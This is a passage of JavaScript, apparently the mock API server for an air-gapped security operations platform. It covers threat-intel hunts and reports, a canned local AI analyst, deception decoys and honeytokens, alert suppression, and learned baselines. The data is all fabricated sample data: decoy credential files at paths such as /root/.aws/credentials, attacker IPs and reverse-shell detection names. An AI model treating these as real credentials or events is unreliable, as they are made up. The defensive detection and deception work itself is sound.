    const hits = st.events.filter((e) => (body.query ? matches(e, body.query) : (body.conditions || []).every((c) => condHit(e, c))));
    return send(200, { hits: hits.length, sample: hits.slice(0, 3), scanned: st.events.length });
  }
  if (p === '/api/intel/hunts' && method === 'GET') return send(200, I.hunts);
  if (p === '/api/intel/hunts' && method === 'POST') {
    if (analyst()) return true;
    const v = checkHunt(body);
    if (!body.name || !v.ok) return send(400, { error: v.error || 'The hunt needs a name.' });
    const h = { id: `hunt${st.nextId++}`, description: '', source: '', query: '', conditions: [], severity: 'medium', enabled: true, ...body, rule_names: v.rules, author: me.username, created: iso(now), updated: iso(now), matches: 0, last_match: null };
    I.hunts.push(h); audit('hunt.create', h.id);
    return send(201, h);
  }
  if ((m = /^\/api\/intel\/hunts\/([^/]+)$/.exec(p))) {
    const h = I.hunts.find((x) => x.id === decodeURIComponent(m[1]));
    if (!h) return send(404, { error: 'No such hunt.' });
    if (method === 'GET') return send(200, h);
    if (analyst()) return true;
    if (method === 'PATCH') { h.enabled = !!body.enabled; return send(200, h); }
    if (method === 'PUT') {
      const v = checkHunt(body);
      if (!v.ok) return send(400, { error: v.error });
      Object.assign(h, { source: '', query: '', conditions: [] }, body, { rule_names: v.rules, updated: iso(now) });
      return send(200, h);
    }
    if (method === 'DELETE') { I.hunts = I.hunts.filter((x) => x !== h); return send(204); }
  }

  // reports
  const reportBody = (b) => ({
    title: b.title, body: b.body || '', tlp: b.tlp || 'clear', published: b.published || null,
    indicators: (b.indicators || []).map((r) => { const i = r.indexOf(':'); const value = r.slice(i + 1); const ioc = st.iocs.find((x) => x.value === value); return { type: r.slice(0, i), value, ioc_id: ioc ? ioc.id : '' }; }),
    objects: (b.objects || []).filter((id) => byId.has(id)).map(node),
    techniques: (b.techniques || []).map((id) => ({ id, name: (I.objects.find((o) => o.external_id === id) || { name: id }).name })),
  });
  if (p === '/api/intel/reports' && method === 'GET') {
    const q = (Q.q || '').toLowerCase();
    return send(200, I.reports.filter((r) => !q || `${r.title} ${r.source}`.toLowerCase().includes(q)).map((r) => ({ id: r.id, title: r.title, tlp: r.tlp, published: r.published, modified: r.modified, source: r.source, indicators: r.indicators.length, objects: r.objects.length, techniques: r.techniques.length })));
  }
  if (p === '/api/intel/reports' && method === 'POST') {
    if (analyst()) return true;
    if (!body.title) return send(400, { error: 'The report needs a title.' });
    const r = { id: `report--0190a000-0000-7000-8000-${String(st.nextId++).padStart(12, '0')}`, created: iso(now), modified: iso(now), author: me.username, source: 'manual', ...reportBody(body) };
    I.reports.push(r); audit('report.create', r.id);
    return send(201, r);
  }
  if ((m = /^\/api\/intel\/reports\/(.+)$/.exec(p))) {
    const r = I.reports.find((x) => x.id === decodeURIComponent(m[1]));
    if (!r) return send(404, { error: 'No such report.' });
    if (method === 'GET') return send(200, r);
    if (analyst()) return true;
    if (method === 'PUT') { Object.assign(r, reportBody(body), { modified: iso(now) }); return send(200, r); }
    if (method === 'DELETE') { I.reports = I.reports.filter((x) => x !== r); return send(204); }
  }

  // warninglists, KEV, vulnerabilities
  const inEntry = (x, v) => {
    const [net, bits] = x.split('/');
    if (!bits || bits === '32') return net === v;
    return v.startsWith(net.split('.').slice(0, Number(bits) / 8).join('.') + '.');
  };
  if (p === '/api/intel/warninglists/check' && method === 'GET') {
    const v = Q.value || '';
    const hits = I.warninglists.filter((l) => l.enabled).flatMap((l) => l.values.filter((x) => inEntry(x, v)).map((entry) => ({ list: l.name, entry })));
    return send(200, { value: v, type: /^[\d.]+$/.test(v) ? 'ip' : 'string', hits });
  }
  if (p === '/api/intel/warninglists' && method === 'GET') return send(200, I.warninglists.map(({ values, ...l }) => l));
  if (p === '/api/intel/warninglists' && method === 'POST') {
    if (analyst()) return true;
    if (!body.name || !Array.isArray(body.list)) return send(400, { error: 'A warninglist needs a name and a list.' });
    const l = { id: `wl${st.nextId++}`, name: body.name, description: body.description || '', type: body.type || 'string', version: body.version || 1, enabled: true, builtin: false, entries: body.list.length, values: body.list.map(String) };
    I.warninglists = I.warninglists.filter((x) => x.name !== l.name || x.builtin);
    I.warninglists.push(l);
    const { values, ...head } = l;
    return send(201, head);
  }
  if ((m = /^\/api\/intel\/warninglists\/([^/]+)$/.exec(p))) {
    const l = I.warninglists.find((x) => x.id === decodeURIComponent(m[1]));
    if (!l) return send(404, { error: 'No such warninglist.' });
    if (method === 'GET') return send(200, l);
    if (analyst()) return true;
    if (method === 'PATCH') { l.enabled = !!body.enabled; return send(200, l); }
    if (method === 'DELETE') {
      if (l.builtin) return send(400, { error: 'A built-in warninglist cannot be deleted; disable it instead.' });
      I.warninglists = I.warninglists.filter((x) => x !== l);
      return send(204);
    }
  }
  if (p === '/api/intel/kev' && method === 'GET') {
    const q = (Q.q || '').toLowerCase();
    return send(200, I.kev.filter((k) => !q || `${k.cve} ${k.vendor} ${k.product} ${k.name}`.toLowerCase().includes(q)).slice(0, Number(Q.limit) || 100));
  }
  if (p === '/api/intel/vulns/match' && method === 'POST') {
    if (!body.os_family || !Array.isArray(body.packages)) return send(400, { error: 'The request needs an os_family and packages.' });
    const names = new Set(body.packages.map((x) => x[0]));
    return send(200, I.vulns.filter((v) => names.has(v.package)));
  }

  // TAXII clients and export
  if (p === '/api/intel/taxii/info' && method === 'GET') return send(200, { discovery: '/taxii2/', collections: I.taxii.collections });
  if (p === '/api/intel/taxii/clients') {
    if (admin()) return true;
    if (method === 'GET') return send(200, I.taxii.clients);
    if (method === 'POST') {
      if (!body.name) return send(400, { error: 'The client needs a name.' });
      const c = { id: `tc${st.nextId++}`, name: body.name, created: iso(now), last_used: null, enabled: true };
      I.taxii.clients.push(c); audit('taxii.create', c.name);
      return send(201, { id: c.id, name: c.name, token: `mock-taxii-token-${c.id}` });
    }
  }
  if ((m = /^\/api\/intel\/taxii\/clients\/([^/]+)$/.exec(p)) && method === 'DELETE') {
    if (admin()) return true;
    I.taxii.clients = I.taxii.clients.filter((c) => c.id !== decodeURIComponent(m[1]));
    return send(204);
  }
  if (p === '/api/intel/export/misp' && method === 'GET') {
    const attrs = st.iocs.map(toIndicator).filter((i) => i.status === 'active').map((i) => ({ type: i.type, value: i.value, to_ids: true }));
    return send(200, { Event: { info: 'airgap-secops active indicators', Attribute: attrs } }, { 'Content-Disposition': 'attachment; filename="airgap-secops-misp.json"' });
  }
  return false;
}

// The local AI analyst (docs/API.md "Analyst"): canned, cited answers built from
// the sample records, streamed as NDJSON when asked, and the request audit.
const ANALYST_MODEL = 'mock-local-7b';
function analystRoutes({ st, p, method, Q, body, send, res, me, audit }) {
  const notice = `generated by ${ANALYST_MODEL}, check before acting`;
  const reqs = (st.analystRequests ||= []);
  if (p === '/api/analyst/status') return send(200, { enabled: true, model: ANALYST_MODEL, streaming: true, notice, tasks: ['incident_summary', 'alert_summary', 'alert_next_steps', 'explain_rule', 'explain_event', 'explain_tree'], ...(me.role === 'admin' ? { endpoint: 'http://10.0.10.2:8080' } : {}) });
  if (p === '/api/analyst/requests') {
    const l = reqs.filter((r) => me.role === 'admin' ? (!Q.user || r.user === Q.user) : r.user === me.username);
    return send(200, l.slice(0, Math.min(Number(Q.limit) || 100, 1000)));
  }
  const record = (task, target, question, sources, answer) => {
    const r = { id: `0190c000-0000-7000-8000-${String(reqs.length + 1).padStart(12, '0')}`, time: iso(Date.now()), user: me.username, task, target, question: question || null, data_ids: sources.map((x) => `${x.kind}:${x.id}`), model: ANALYST_MODEL, prompt_tokens: 1800, completion_tokens: 160, duration_ms: 2400, status: 'ok', error: null, answer };
    reqs.unshift(r);
    audit(`analyst.${task}`, target, `request ${r.id}`);
    return r;
  };
  if (p === '/api/analyst/query' && method === 'POST') {
    if (!String(body.question || '').trim()) return send(400, { error: 'Ask a question in plain English.' });
    const q = /fail|login|brute/i.test(body.question) ? 'action=login_failure | stats count by src_ip | sort -count' : `"${String(body.question).split(/\s+/).slice(-1)[0].replace(/[^\w.-]/g, '')}" | head 50`;
    const r = record('query', 'search', body.question, [{ kind: 'field', id: 'action' }, { kind: 'field', id: 'src_ip' }], q);
    return send(200, { request_id: r.id, query: q, valid: true, error: null, at: null, attempts: 1, model: ANALYST_MODEL, notice, tokens: { prompt: 900, completion: 30 } });
  }
  if (p !== '/api/analyst/ask' || method !== 'POST') return send(404, { error: `No route for ${method} ${p}.` });
  const counters = {};
  const sources = [];
  const PFX = { incident: 'INC', alert: 'AL', event: 'EV', process: 'PR', entity: 'EN', intel: 'IN', rule: 'RU', playbook: 'PB', action: 'RA', timeline: 'WR' };
  const add = (kind, id, label, href) => { counters[kind] = (counters[kind] || 0) + 1; const ref = PFX[kind] + counters[kind]; sources.push({ ref, kind, id, label, href }); return ref; };
  const alertRefs = (al) => al.map((a) => add('alert', a.id, a.title, `#/alerts/${a.id}`));
  const eventRefs = (al) => al.flatMap((a) => a.event_ids.slice(0, 2)).map((id) => st.events.find((e) => e.id === id)).filter(Boolean).map((e) => add('event', e.id, `${e.host} ${e.message.slice(0, 50)}`, `#/search?q=${encodeURIComponent('id=' + e.id)}&from=-30d&to=now`));
  const entRefs = (ents) => ents.map((e) => add('entity', `${e.kind}:${e.value}`, `${e.kind}:${e.value}`, `#/entities/${encodeURIComponent(e.kind + ':' + e.value)}`));
  let answer;
  const id = String(body.id || '');
  switch (body.task) {
    case 'incident_summary': {
      const inc = st.incidents.find((i) => i.id === id);
      if (!inc) return send(404, { error: 'incident not found' });
      const I = add('incident', inc.id, `INC-${String(inc.number).padStart(4, '0')} ${inc.title}`, `#/incidents/${inc.id}`);
      const al = inc.alert_ids.map((a) => st.alerts.find((x) => x.id === a)).filter(Boolean);
      const A = alertRefs(al); const E = eventRefs(al); const N = entRefs(inc.entities);
      answer = `What happened\n${inc.title} [${I}]. ${al.map((a, i) => `${a.summary} [${A[i]}]`).join(' ')}${E.length ? ` The first matching event is [${E[0]}].` : ''}\n\nScope\n${inc.entities.map((e) => `${e.kind}:${e.value}`).join(', ')} [${N.join(', ')}].\n\nLikely technique\n${[...new Set(al.flatMap((a) => a.techniques.map((t) => t.id)))].join(', ') || 'none named in the data'} [${A[0]}].\n\nConfidence\nMedium: the alerts agree, but no endpoint data confirms what ran after the login.\n\nWhat is unknown\nWhether the session that followed the login ran commands; the data holds no shell history.`;
      break;
    }
    case 'alert_summary': case 'alert_next_steps': {
      const a = st.alerts.find((x) => x.id === id);
      if (!a) return send(404, { error: 'alert not found' });
      const [A] = alertRefs([a]); const E = eventRefs([a]); entRefs(a.entities);
      if (body.task === 'alert_summary') { answer = `What happened\n${a.summary} [${A}]${E.length ? ` [${E[0]}]` : ''}.\n\nConfidence\nMedium.\n\nWhat is unknown\nWhat happened after the alert.`; break; }
      const pb = st.playbooks.filter((x) => x.enabled).map((x) => add('playbook', x.id, x.name, `#/playbooks/${x.id}`));
      const ra = ['isolate', 'triage'].map((x) => add('action', x, `${x} on web1`, `#/endpoints/${st.agents[0].id}`));
      answer = `1. Confirm the source in threat intel and search its other activity [${A}].\n2. Run the ${st.playbooks[0].name} playbook as a dry run first [${pb[0]}].\n3. Collect a triage bundle from the host before changing anything [${ra[1]}].\n4. Isolate the host only if the login is confirmed as not yours [${ra[0]}].\nThese are suggestions; nothing has been run.`;
      break;
    }
    case 'explain_rule': {
      const r = st.rules.find((x) => x.id === id);
      if (!r) return send(404, { error: 'rule not found' });
      const R = add('rule', r.id, r.title, `#/detections/${r.id}`);
      answer = `${r.title} [${R}] looks for repeated failures from one source within a short window and maps to ${r.techniques.join(', ')}. It can fire on a misconfigured client retrying an old password. Check a hit by searching the source's other activity and whether any login succeeded.`;
      break;
    }
    case 'explain_event': {
      const e = st.events.find((x) => x.id === id);
      if (!e) return send(404, { error: 'event not found' });
      const [E] = eventRefs([{ event_ids: [e.id] }]);
      answer = `${e.message} [${E}]. It came from ${e.host} through ${e.source}. On its own it is ${e.severity === 'high' ? 'suspicious' : 'routine'}; what came before and after it is unknown from this event alone.`;
      break;
    }
    case 'explain_tree': {
      const pr = st.tree.processes.find((x) => x.entity_id === id);
      if (!pr) return send(404, { error: 'process not found' });
      const P = st.tree.processes.slice(0, 4).map((x) => add('process', x.entity_id, `${x.name} pid ${x.pid} on ${x.host}`, `#/endpoints/tree/${x.entity_id}`));
      answer = `The chain starts at ${st.tree.processes[0].name} [${P[0]}] and leads to ${pr.name} [${P[P.length - 1]}], which opened an outbound connection and wrote a cron file. The cron write suggests persistence (T1053). Whether the connection carried commands is unknown.`;
      break;
    }
    default: return send(400, { error: `unknown task ${JSON.stringify(body.task)}` });
  }
  const r = record(body.task, id, body.question, sources, answer);
  const cites = [...new Set([...answer.matchAll(/\[([A-Z]{2,3}\d+(?:,\s*[A-Z]{2,3}\d+)*)\]/g)].flatMap((x) => x[1].split(/,\s*/)))];
  const done = { request_id: r.id, task: body.task, target: id, model: ANALYST_MODEL, notice, answer, citations: cites.filter((c) => sources.some((x) => x.ref === c)), unknown_citations: cites.filter((c) => !sources.some((x) => x.ref === c)), sources, dropped: 0, tokens: { prompt: 1800, completion: 160 }, duration_ms: 2400 };
  if (!body.stream) return send(200, done);
  res.writeHead(200, { 'Content-Type': 'application/x-ndjson; charset=utf-8' });
  res.write(JSON.stringify({ type: 'start', request_id: r.id, task: body.task, model: ANALYST_MODEL, notice, sources, dropped: 0 }) + '\n');
  const step = Math.ceil(answer.length / 6);
  for (let i = 0; i < answer.length; i += step) res.write(JSON.stringify({ type: 'delta', text: answer.slice(i, i + step) }) + '\n');
  return res.end(JSON.stringify({ type: 'done', ...done }) + '\n');
}

// Deception sample: decoys on the sample agents in every status, tokens of each
// kind, and touches tied to the sample incident by source address.
function deceptionSample(st) {
  const now = st.now;
  const MIN = 60000, HOUR = 3600000, DAY = 86400000;
  const ag = (host) => st.agents.find((a) => a.hostname === host);
  const L = (id, host, name, protocol, port, status, extra = {}) => ({
    id, agent_id: ag(host).id, hostname: host, name, protocol, bind: '0.0.0.0', port, banner: null, hostname_claimed: undefined, enabled: status !== 'disabled',
    created: iso(now - 9 * DAY), created_by: 'admin', touches: 0, last_touched: null, status, status_detail: null, ...extra,
  });
  const listeners = [
    L('dl-1', 'web1', 'backup ssh', 'ssh', 22, 'listening', { touches: 3, last_touched: iso(now - 26 * MIN) }),
    L('dl-2', 'nas', 'storage admin', 'http', 80, 'error', { status_detail: 'binding 0.0.0.0:80: Address in use' }),
    L('dl-3', 'build01', 'cache', 'redis', 6379, 'agent offline'),
    L('dl-4', 'web1', 'reporting db', 'mysql', 3306, 'disabled'),
  ];
  for (const l of listeners) delete l.hostname_claimed;
  const T = (id, kind, label, extra = {}) => ({
    id, kind, label, agent_id: null, path: null, dns_name: null, url: null, format: null, summary: '', file_name: null,
    created: iso(now - 6 * DAY), created_by: 'admin', touches: 0, last_touched: null, hostname: null, ...extra,
  });
  const tokens = [
    T('dtk-1', 'aws', 'web1 AWS keys', { agent_id: ag('web1').id, hostname: 'web1', path: '/root/.aws/credentials', summary: 'AKIAIOSFODNN7EXAMPLE', file_name: 'credentials', touches: 1, last_touched: iso(now - 31 * MIN) }),
    T('dtk-2', 'env', 'billing .env', { agent_id: ag('nas').id, hostname: 'nas', path: '/srv/billing/.env', dns_name: 'db-k3x9q2m7wa.canary.secops.example', summary: 'postgres://app_rw@db-k3x9q2m7wa.canary.secops.example', file_name: '.env' }),
    T('dtk-3', 'dns', 'wiki backup host', { dns_name: 'files-7hq2xk9m3p.canary.secops.example', summary: 'files-7hq2xk9m3p.canary.secops.example', touches: 1, last_touched: iso(now - 2 * HOUR) }),
    T('dtk-4', 'url', 'runbook link', { url: 'https://10.0.10.62:8443/api/deception/t/q8m2kx7w4p1z9c3v5b6n0a2s', summary: 'https://10.0.10.62:8443/api/deception/t/q8m2kx7w4p1z9c3v5b6n0a2s' }),
    T('dtk-5', 'document', 'Network passwords', { format: 'docx', url: 'https://10.0.10.62:8443/api/deception/t/z1x2c3v4b5n6m7a8s9d0f1g2', summary: 'https://10.0.10.62:8443/api/deception/t/z1x2c3v4b5n6m7a8s9d0f1g2', file_name: 'network-passwords.docx' }),
  ];
  const inc = st.incidents[0];
  const linked = [{ id: inc.id, number: inc.number, title: inc.title, severity: inc.severity, status: inc.status }];
  const touch = (n, ago, kind, action, extra) => ({
    id: `dt-${n}`, time: iso(now - ago), kind, action, token_id: null, listener_id: null, target: null, agent_id: null, host: 'web1', src_ip: null, src_port: null, dst_port: null,
    community_id: null, user: null, summary: '', detail: {}, incidents: [], ...extra,
  });
  const touches = [
    touch(1, 26 * MIN, 'deception.ssh', 'login_attempt', { listener_id: 'dl-1', target: 'backup ssh', agent_id: ag('web1').id, src_ip: '203.0.113.7', src_port: 51544, dst_port: 22, community_id: '1:Q9ZBc/+4rXw2sL0mYhVn7aEo1Tg=', user: 'root', summary: '203.0.113.7 tried 2 logins as root on decoy backup ssh (ssh port 22)', detail: { 'deception.usernames': 'root', 'deception.attempts': '2', 'ssh.client': 'SSH-2.0-libssh2_1.11.0' }, incidents: linked }),
    touch(2, 31 * MIN, 'deception.file', 'file_copy', { token_id: 'dtk-1', target: 'web1 AWS keys', agent_id: ag('web1').id, summary: 'cp copied the honeytoken /root/.aws/credentials', detail: { 'file.path': '/root/.aws/credentials', 'process.executable': '/usr/bin/cp' } }),
    touch(3, 2 * HOUR, 'deception.dns', 'dns_lookup', { token_id: 'dtk-3', target: 'wiki backup host', host: 'sensor01', src_ip: '10.0.10.77', summary: '10.0.10.77 looked up the canary name files-7hq2xk9m3p.canary.secops.example of wiki backup host', detail: { 'dns.question.name': 'files-7hq2xk9m3p.canary.secops.example', 'deception.observed_by': 'ndr.dns' } }),
  ];
  return { listeners, tokens, touches };
}

function deceptionRoutes({ st, p, method, Q, body, send, res, admin, analyst, audit }) {
  const D = (st.deception ||= deceptionSample(st));
  const now = iso(Date.now());
  const summary = () => ({
    listeners: D.listeners.length, listeners_enabled: D.listeners.filter((l) => l.enabled).length, tokens: D.tokens.length,
    touches_24h: D.touches.length, touches_total: D.touches.length, sources_24h: new Set(D.touches.map((t) => t.src_ip).filter(Boolean)).size,
    last_touch: D.touches[0]?.time || null, dns_zone: 'canary.secops.example', url_base: 'https://10.0.10.62:8443',
  });
  const protocols = [['ssh', 22], ['http', 80], ['telnet', 23], ['ftp', 21], ['smb', 445], ['mysql', 3306], ['redis', 6379], ['tcp', 9000]];
  const kinds = [['aws', true, '/root/.aws/credentials', null], ['env', true, '/opt/app/.env', null], ['ssh_key', true, '/root/.ssh/id_ed25519_deploy', null], ['kubeconfig', true, '/root/.kube/config', null], ['dns', false, null, 'dns_zone'], ['url', false, null, 'url_base'], ['document', true, '/root/Documents/network-passwords.html', 'url_base']];
  let m;
  if (p === '/api/deception' && method === 'GET') {
    return send(200, { enabled: true, summary: summary(), protocols: protocols.map(([protocol, default_port]) => ({ protocol, default_port })), token_kinds: kinds.map(([kind, file, default_path, needs]) => ({ kind, file, default_path, needs })) });
  }
  if (p === '/api/deception/listeners' && method === 'GET') return send(200, D.listeners.filter((l) => !Q.agent || l.agent_id === Q.agent));
  if (p === '/api/deception/listeners' && method === 'POST') {
    if (admin()) return;
    const a = st.agents.find((x) => x.id === body.agent_id);
    if (!a) return send(404, { error: 'agent not found' });
    const port = body.port || (protocols.find((x) => x[0] === body.protocol) || [])[1];
    if (!port) return send(400, { error: 'unknown protocol' });
    if (D.listeners.some((l) => l.agent_id === a.id && l.port === port)) return send(409, { error: `the agent already has a decoy on 0.0.0.0 port ${port}` });
    const l = { id: `dl-${st.nextId++}`, agent_id: a.id, hostname: a.hostname, name: body.name || `${body.protocol}-${port}`, protocol: body.protocol, bind: body.bind || '0.0.0.0', port, banner: body.banner || null, enabled: true, created: now, created_by: 'admin', touches: 0, last_touched: null, status: 'pending', status_detail: null };
    D.listeners.push(l); audit('deception.listener.add', l.id, `${l.protocol} port ${l.port}`);
    return send(201, l);
  }
  if ((m = /^\/api\/deception\/listeners\/([^/]+)$/.exec(p))) {
    if (admin()) return;
    const l = D.listeners.find((x) => x.id === m[1]);
    if (!l) return send(404, { error: 'listener not found' });
    if (method === 'PATCH') { l.enabled = !!body.enabled; l.status = l.enabled ? 'pending' : 'disabled'; audit('deception.listener.toggle', l.id); return send(200, l); }
    if (method === 'DELETE') { D.listeners = D.listeners.filter((x) => x !== l); audit('deception.listener.delete', l.id); return send(204); }
  }
  if (p === '/api/deception/tokens' && method === 'GET') return send(200, D.tokens.filter((t) => (!Q.agent || t.agent_id === Q.agent) && (!Q.kind || t.kind === Q.kind)));
  if (p === '/api/deception/tokens' && method === 'POST') {
    if (admin()) return;
    const k = kinds.find((x) => x[0] === body.kind);
    if (!k) return send(400, { error: 'unknown token kind' });
    if (!body.label) return send(400, { error: 'the token needs a label' });
    if (body.agent_id && !k[1]) return send(400, { error: `a ${k[0]} token is not a file; it cannot be planted on an agent` });
    const a = body.agent_id ? st.agents.find((x) => x.id === body.agent_id) : null;
    if (body.agent_id && !a) return send(404, { error: 'agent not found' });
    const t = { id: `dtk-${st.nextId++}`, kind: k[0], label: body.label, agent_id: a ? a.id : null, hostname: a ? a.hostname : null, path: a ? body.path || k[2] : null, dns_name: null, url: null, format: body.format || null, summary: 'generated', file_name: null, created: now, created_by: 'admin', touches: 0, last_touched: null };
    D.tokens.unshift(t); audit('deception.token.create', t.id, t.kind);
    return send(201, t);
  }
  if ((m = /^\/api\/deception\/tokens\/([^/]+)\/file$/.exec(p)) && method === 'GET') {
    if (analyst()) return;
    const t = D.tokens.find((x) => x.id === m[1]);
    if (!t) return send(404, { error: 'token not found' });
    res.writeHead(200, { 'Content-Type': 'application/octet-stream', 'Content-Disposition': `attachment; filename="${t.file_name || t.kind + '.txt'}"` });
    return res.end(`fake ${t.kind} token ${t.summary}\n`);
  }
  if ((m = /^\/api\/deception\/tokens\/([^/]+)$/.exec(p))) {
    const t = D.tokens.find((x) => x.id === m[1]);
    if (!t) return send(404, { error: 'token not found' });
    if (method === 'GET') return send(200, { ...t, touch_history: D.touches.filter((x) => x.token_id === t.id) });
    if (method === 'DELETE') { if (admin()) return; D.tokens = D.tokens.filter((x) => x !== t); audit('deception.token.delete', t.id); return send(204); }
  }
  if (p === '/api/deception/touches' && method === 'GET') {
    const l = D.touches.filter((t) => (!Q.token || t.token_id === Q.token) && (!Q.listener || t.listener_id === Q.listener) && (!Q.agent || t.agent_id === Q.agent) && (!Q.src || t.src_ip === Q.src));
    return send(200, l.slice(0, Math.min(Number(Q.limit) || 200, 1000)));
  }
  return false;
}

// Noise reduction (docs/API.md "Noise"): ingest filters, suppressions,
// throttles, known-good lists, edge filters, the report and the change log.
function noiseState(now) {
  const t = (h) => iso(now - h * 3600e3);
  const hits = (m, d, a) => ({ matched: m, dropped: d, aggregated: a });
  return {
    filters: [
      { id: 'systemd-user-sockets', name: 'systemd user-session socket announcements', owner: 'airgap-secops', reason: 'Every SSH login starts a systemd user manager that announces its sockets.', created: t(240), enabled: true, position: 10, shipped: true,
        match: { conditions: [{ field: 'process', op: 'startswith', value: 'systemd' }, { field: 'message', op: 'startswith', value: 'listening on ' }, { field: 'systemd.manager', op: 'eq', value: 'user' }] },
        action: { type: 'aggregate', by: ['host', 'message'], window_secs: 900 }, hits_24h: hits(4368, 0, 4368), hits_7d: hits(30577, 0, 30577) },
      { id: 'sensor-arp', name: 'Sensor ARP records', owner: 'airgap-secops', reason: 'One ARP record per pair per hour is enough for the inventory.', created: t(240), enabled: false, position: 20, shipped: true,
        match: { conditions: [{ field: 'kind', op: 'eq', value: 'ndr.arp' }] }, action: { type: 'aggregate', by: ['host', 'src_ip', 'source.mac'], window_secs: 3600 }, hits_24h: hits(0, 0, 0), hits_7d: hits(0, 0, 0) },
    ],
    held: 3,
    suppressions: [
      { id: 'bl-5d1c0e2a9b7f4410', name: 'Baseline: ndr-ssh-nonstandard-port host:sensor-1 ip:10.20.0.10 ip:10.20.0.30 port 2222/tcp', rule: 'ndr-ssh-nonstandard-port', conditions: [{ field: 'entities', op: 'eq', value: 'host:sensor-1,ip:10.20.0.10,ip:10.20.0.30' }, { field: 'destination.port', op: 'eq', value: '2222' }, { field: 'network.transport', op: 'eq', value: 'tcp' }], reason: 'Learned baseline: seen in 71 hours on 3 days, 1291 alerts, no escalation; the guard passed', author: 'baseline', created: t(20), expires: t(-24 * 89), enabled: true, origin: 'baseline', suppressed_24h: 287, suppressed_7d: 1004 },
      { id: 'git-ssh', name: 'Build server git over SSH', rule: 'ndr-ssh-nonstandard-port', conditions: [{ field: 'ip', op: 'eq', value: '10.0.20.10' }], reason: 'Expected git over SSH.', author: 'admin', created: t(30), enabled: true, suppressed_24h: 11, suppressed_7d: 63 },
    ],
    suppressed: [
      { id: uuid(9101), time: t(1), rule_id: 'ndr-ssh-nonstandard-port', title: 'SSH on a non-standard port', severity: 'low', risk: 10, techniques: [], entities: [{ kind: 'ip', value: '10.0.20.10' }], event_ids: [], summary: 'SSH on port 2222', suppressed: true, status: 'suppressed', suppression_id: 'forge-ssh' },
    ],
    throttles: [{ rule_id: 'ndr-beacon', window_secs: 3600, reason: 'One beacon alert per pair and hour', author: 'admin', created: t(48) }],
    windows: [{ rule_id: 'ndr-beacon', entities: 'ip:10.0.0.5,ip:203.0.113.7', alert_id: uuid(1), incident_id: uuid(101), first: t(0.8), last: t(0.1), count: 7, window_end: t(-0.2) }],
    known: [
      { id: 1, kind: 'service', value: '10.0.20.10>10.0.10.50:2222/tcp', note: 'The build server fetches from the git server', author: 'admin', created: t(30), expires: null },
      { id: 2, kind: 'ip', value: '10.0.10.0/24', note: 'Lab services', author: 'admin', created: t(30), expires: null },
    ],
    edge: { skip_kinds: ['ndr.arp'], ignore_hosts: [], ignore_nets: [], ignore_ports: [5353], capture_filter: 'not (udp port 5353 or arp)' },
    version: 'a1b2c3d4e5f60718',
  };
}

// The learned baseline (docs/API.md "Learned baseline"): example hosts and
// documentation addresses only.
function baselineState(now) {
  const t = (h) => iso(now - h * 3600e3);
  const ev = (hours, days, alerts, extra = {}) => ({ hours, days, alerts, suppressed: 0, incidents: 0, escalated: 0, first_seen: t(days * 24), last_seen: t(0.2), ...extra });
  const pass = (warn) => ({ time: t(0.02), passed: true, reasons: [], warnings: warn ? ['intel screening is inactive: the indicator store has no active indicators'] : [] });
  const g = (id, rule, entities, status, o = {}) => ({
    id, scope: { rule_id: rule, entities, ...(o.scope || {}) }, status, internal: o.internal ?? true, title: o.title || rule, sample: o.sample || rule,
    first_seen: t(o.age || 72), last_seen: t(0.2), alerts: o.alerts || 100, max_severity: 'low', evidence: o.evidence || ev(30, 2, 100), guard: o.guard ?? null,
    note: o.note || '', activated: o.activated || null, approved_by: o.approved_by || null, expires: o.expires || null, last_clean: o.last_clean || null,
    revoked: o.revoked || null, revoked_by: o.revoked_by || null, mode: o.internal === false ? 'propose' : 'auto', suppressed_24h: o.s24 || 0, suppressed_7d: o.s7 || 0,
  });
  return {
    groups: [
      g('bl-5d1c0e2a9b7f4410', 'ndr-ssh-nonstandard-port', ['host:sensor-1', 'ip:10.20.0.10', 'ip:10.20.0.30'], 'active', { scope: { port: '2222', proto: 'tcp' }, evidence: ev(71, 3, 1291, { suppressed: 1004 }), guard: pass(true), note: 'made automatically', activated: t(20), expires: t(-24 * 89), last_clean: t(0.02), s24: 287, s7: 1004 }),
      g('bl-0a4e9c1d2b3f5867', 'ndr.beacon', ['ip:10.20.0.1', 'ip:10.20.0.255'], 'active', { scope: { port: '10001', proto: 'udp' }, evidence: ev(72, 3, 25920), guard: pass(true), note: 'made automatically', activated: t(30), expires: t(-24 * 88), last_clean: t(0.02), s24: 8640, s7: 25920 }),
      g('bl-7c2b8e0f1a6d3954', 'ndr.beacon', ['ip:10.20.0.40', 'ip:198.51.100.80'], 'proposed', { internal: false, scope: { port: '443', proto: 'tcp' }, evidence: ev(48, 2, 192), guard: pass(true), note: 'waits for an admin: it names a public address or a domain' }),
      g('bl-2f9a1c7e5b0d8463', 'new-listening-service', ['host:app-2', 'process:systemd'], 'learning', { scope: { summary: '^New listening service: Listening on Example Socket\\.$' }, evidence: ev(9, 1, 9), note: 'seen in 9 of 24 hours and 1 of 2 days' }),
      g('bl-9e3d5a0b7c1f2468', 'ndr.beacon', ['ip:10.20.0.41', 'ip:203.0.113.66'], 'refused', { internal: false, scope: { port: '443', proto: 'tcp' }, evidence: ev(50, 3, 300), guard: { time: t(0.5), passed: false, reasons: ['ip:203.0.113.66 matches the active ip indicator 203.0.113.66 from example-feed'], warnings: [] }, note: 'refused by the guard: ip:203.0.113.66 matches the active ip indicator 203.0.113.66 from example-feed' }),
      g('bl-4b6c8d0e2f1a3579', 'ueba.rare-process', ['host:build-1', 'process:/usr/bin/example-tool'], 'revoked', { scope: { summary: '^Rare process /usr/bin/example-tool on build-1$' }, note: 'the guard failed: host:build-1 was named by the high alert edr-reverse-shell', revoked: t(5), revoked_by: 'baseline', activated: t(200) }),
    ],
    overrides: {},
    defaults: ['ndr.beacon', 'ndr.new-destination', 'ndr.rare-ja4', 'ndr.cert-self-signed', 'ndr.cert-expired', 'ndr.cert-mismatch', 'ndr.dns-nxdomain', 'ndr-ssh-nonstandard-port', 'ndr-dns-new-domain-entropy', 'new-listening-service', 'ueba.*'],
    lastRun: t(0.4),
  };
}

const BLOCKED_RULE = /^(intel\.|ioc-|dns-ioc-domain$|ndr-tls-intel-match$|deception|edr-canary-touched$|integrity|audit-log-cleared$|contain|edr-isolation-applied$|patching-|edr-kev-vulnerable-package$|crown|linux-crown-|forge-|vault-|esxi-|vcenter-|ha-|cloudflare-|rba\.|noise\.)/;

function baselineRoutes({ st, p, method, body, send, admin, analyst, audit, me }) {
  const B = (st.baseline ||= baselineState(st.now));
  let m;
  const eligibility = (rule) => {
